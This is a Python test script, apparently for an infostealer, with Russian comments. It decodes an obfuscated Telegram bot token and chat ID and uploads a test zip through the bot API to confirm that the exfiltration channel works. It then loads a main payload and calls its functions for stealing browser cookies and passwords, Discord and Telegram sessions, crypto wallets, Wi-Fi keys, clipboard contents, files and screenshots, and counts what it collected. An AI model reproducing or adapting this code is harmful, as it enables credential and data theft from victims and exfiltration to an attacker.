# language: Python 3.11+, file: diag.py
import base64, urllib.request, zipfile, io, json, runpy

# 1. Проверка отправки маленького файла
TG_TOKEN = base64.b64decode("OTE2OTQ4NzE0NDpBQUdTVDktSEV2Q2lJeHZ4aTVhY05QeW5RUGo2UmxFUmtVMA==").decode()
TG_CHAT_ID = base64.b64decode("MTg3NDE5NTEyOQ==").decode()

z = io.BytesIO()
with zipfile.ZipFile(z, "w") as zf:
    zf.writestr("t.json", "{}")
zbytes = z.getvalue()

b = "----x"
body = (
    f"--{b}\r\n"
    f"Content-Disposition: form-data; name=\"chat_id\"\r\n\r\n{TG_CHAT_ID}\r\n"
    f"--{b}\r\n"
    f"Content-Disposition: form-data; name=\"document\"; filename=\"t.zip\"\r\n"
    f"Content-Type: application/zip\r\n\r\n"
).encode() + zbytes + f"\r\n--{b}--\r\n".encode()

req = urllib.request.Request(
    f"https://api.telegram.org/bot{TG_TOKEN}/sendDocument",
    data=body,
    headers={"Content-Type": f"multipart/form-data; boundary={b}"}
)

try:
    r = urllib.request.urlopen(req, timeout=20)
    print("sendDocument test:", r.status, r.read().decode()[:300])
except Exception as e:
    print("sendDocument err:", repr(e))

# 2. Замер размера и содержимого основного payload
g = runpy.run_path("__main__.py")
payload = {
    "sysinfo": g["sysinfo"](),
    "browsers": g["steal_browsers"](),
    "discord": g["steal_discord"](),
    "telegram": g["steal_telegram"](),
    "steam": g["steam"] if "steam" in g else {},
    "wallets": g["steal_wallets"](),
    "wifi": g["steal_wifi"](),
    "clipboard": g["steal_clipboard"](),
    "files": g["steal_files"](),
    "screenshot": g["screenshot"](),
}
raw_json = json.dumps(payload, ensure_ascii=False).encode("utf-8")
print("payload json bytes:", len(raw_json))
print("cookies:", len(payload["browsers"]["cookies"]))
print("passwords:", len(payload["browsers"]["passwords"]))
print("files:", len(payload["files"]))
print("errors:", payload["browsers"].get("errors"))